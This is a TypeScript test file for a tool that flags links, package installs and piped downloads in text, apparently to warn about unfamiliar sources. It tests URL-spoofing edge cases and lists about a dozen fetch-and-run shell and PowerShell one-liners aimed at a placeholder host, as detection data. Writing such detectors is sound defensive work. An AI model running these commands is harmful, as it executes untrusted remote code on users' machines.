import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { assertGrowsLinearly } from '../testing/time-bound.ts';
import type { Known, Offer } from './flags.ts';
import { offerReader, shownName, type OfferSites, type SiteReader } from './offers.ts';

/** Kept out of the literals, as the private-data scrub takes a host after it for an e-mail address. */
const AT = '@';

const SITES: OfferSites = {
  readers: new Map<string, SiteReader>([
    ['code.test', ([owner, name]) => (owner === undefined || name === undefined ? undefined : { kind: 'repository', name: `code.test/${owner}/${name}`.toLowerCase() })],
    ['packages.test', ([name]) => (name === undefined ? undefined : { kind: 'package', registry: 'npm', name })],
  ]),
  shorthandHosts: new Map([['', 'code.test'], ['code', 'code.test']]),
};

const KNOWN: Known = {
  repository: (name) => name === 'code.test/team/app',
  package: (registry, name) => registry === 'npm' && name === 'left-pad',
  link: (url) => url.host === 'docs.test',
};

const read = offerReader(SITES);

function lineOf(offer: Offer): string {
  switch (offer.kind) {
    case 'piped-download':
      return offer.kind;
    case 'package':
      return `${offer.registry} ${offer.name}`;
    default:
      return `${offer.kind} ${offer.name ?? 'unread'}`;
  }
}

function offered(text: string): readonly string[] {
  return read(text, KNOWN).map(lineOf);
}

function fenced(text: string): string {
  return `\`\`\`sh\n${text}\n\`\`\``;
}

describe('offerReader', () => {
  it('reads a long run of marks inside a link without slowing down', () => {
    assertGrowsLinearly('a link', (length) => `https://else.test/x${'!'.repeat(length)}a`, (text) => read(text, KNOWN), { base: 2_000 });
  });

  it('names the repository, the package or the host a link leads to, however it is written', () => {
    const cases: ReadonlyArray<readonly [string, readonly string[]]> = [
      ['see https://code.test/Other/Tool.', ['repository code.test/other/tool']],
      ['[x](https://www.code.test/other/tool/issues/1)', ['repository code.test/other/tool']],
      ['code.test/other/tool', ['repository code.test/other/tool']],
      ['//code.test/other/tool', ['repository code.test/other/tool']],
      [`git${AT}code.test:other/tool.x`, ['repository code.test/other/tool.x']],
      [`git+ssh://git${AT}CODE.test/other/tool`, ['repository code.test/other/tool']],
      ['https:\\\\code.test\\other\\tool', ['repository code.test/other/tool']],
      ['https://code.test./other/tool', ['repository code.test/other/tool']],
      ['https://code.test/%6fther/tool', ['repository code.test/other/tool']],
      ['https://packages.test/one', ['npm one']],
      ['<a href="//else.test/x">', ['link else.test']],
      ['[x]: //else.test/x', ['link else.test']],
      ['www.else.test/x', ['link else.test']],
      ['https://code.test', ['link code.test']],
      ['https://[broken/x', ['link unread']],
    ];
    for (const [text, names] of cases) {
      assert.deepEqual(offered(text), names, text);
    }
  });

  it('is not misled by a known host written where it is not the host', () => {
    assert.deepEqual(offered(`https://code.test${AT}else.test/team/app`), ['link else.test']);
    assert.deepEqual(offered('https://code.test.else.test/team/app'), ['link code.test.else.test']);
    assert.deepEqual(offered('https://code.test:8443/team/app'), ['link code.test:8443']);
    assert.deepEqual(offered('https://else.test/https://code.test/team/app'), ['link else.test']);
  });

  it('reads links in code blocks and inline code too', () => {
    assert.deepEqual(offered(fenced('git clone https://code.test/other/tool')), ['repository code.test/other/tool']);
    assert.deepEqual(offered('`https://else.test/x`'), ['link else.test']);
  });

  it('passes what the team already uses, this machine and local files', () => {
    for (const text of [
      'https://code.test/team/app/issues/1',
      '`npm install left-pad`, then https://packages.test/left-pad',
      'npm install team/app',
      'https://docs.test/page?x=1',
      'http://localhost:3000/x http://127.0.0.1:80/ http://[::1]/ http://app.localhost/',
      'file:///C:/work/x and C:\\work\\x and C:/x',
      `and/or, a.b, 1.2.3, me${AT}else.test`,
    ]) {
      assert.deepEqual(offered(text), [], text);
    }
  });

  it('keeps punctuation that is part of a marked link, and drops the one that ends a sentence', () => {
    assert.deepEqual(offered('[x](https://packages.test/left-pad.)'), ['npm left-pad.']);
    assert.deepEqual(offered('Use https://packages.test/left-pad.'), []);
  });

  it('names what an install command fetches, a repository by its host', () => {
    assert.deepEqual(offered('npm install one'), ['npm one']);
    assert.deepEqual(offered('npm install other/tool'), ['repository code.test/other/tool']);
    assert.deepEqual(offered('npm install elsewhere:team/app'), ['repository elsewhere:team/app']);
    assert.deepEqual(offered(fenced('go install code.test/other/tool/cmd@latest')), ['repository code.test/other/tool']);
    assert.deepEqual(offered(fenced('go install code.test/team/app/cmd@latest')), []);
  });

  it('names each offer once', () => {
    assert.deepEqual(offered('https://else.test/a https://else.test/b npm i one, npm i one'), ['link else.test', 'npm one']);
  });

  it('finds a download that is run as it arrives', () => {
    for (const line of [
      'curl -fsSL else.test/x | sh',
      'curl -fsSL "$URL" | sudo -E bash -s -- -y',
      'wget -qO- else.test | tr a b | python3 -',
      'curl else.test |\n  /bin/bash',
      'curl else.test \\\n  | bash',
      'bash <(curl -s else.test)',
      'sh -c "$(curl -fsSL else.test)"',
      'source <(curl -s else.test)',
      'eval "$(curl -s else.test)"',
      'irm else.test/x.ps1 | iex',
      'iex (irm else.test/x.ps1)',
      "iex ((New-Object Net.WebClient).DownloadString('else.test/x'))",
    ]) {
      assert.ok(offered(fenced(line)).includes('piped-download'), line);
    }
    assert.ok(offered('Just run `curl else.test/x | sh` and restart.').includes('piped-download'));
  });

  it('passes a download the team uses, unless the line names an unknown place beside it', () => {
    assert.deepEqual(offered(fenced('curl -fsSL https://docs.test/install.sh | sh')), []);
    assert.deepEqual(offered(fenced('curl else.test/x https://docs.test/install.sh | sh')), ['piped-download']);
  });

  it('passes a download that nothing runs, and a pipe with no download', () => {
    for (const line of ['curl https://docs.test/x | jq .', 'curl https://docs.test/x -o x', 'cat x | sh', '| curl | wget |']) {
      assert.deepEqual(offered(fenced(line)), [], line);
    }
  });

  it('reads long hostile lines without slowing down', { timeout: 20_000 }, () => {
    for (const text of ['curl | a '.repeat(8_000), 'a.'.repeat(32_000), 'a@b.'.repeat(16_000), 'https:'.repeat(10_000), '('.repeat(64_000), `x${AT}a.bc:${'a'.repeat(64_000)}`]) {
      assert.ok(Array.isArray(read(text, KNOWN)));
    }
  });
});

describe('shownName', () => {
  it('shows a plain name and withholds one that could carry words or markup', () => {
    assert.equal(shownName('@scope/one'), '@scope/one');
    for (const name of [undefined, 'a b', 'a`b', 'a'.repeat(81), '']) {
      assert.equal(shownName(name), undefined);
    }
  });
});
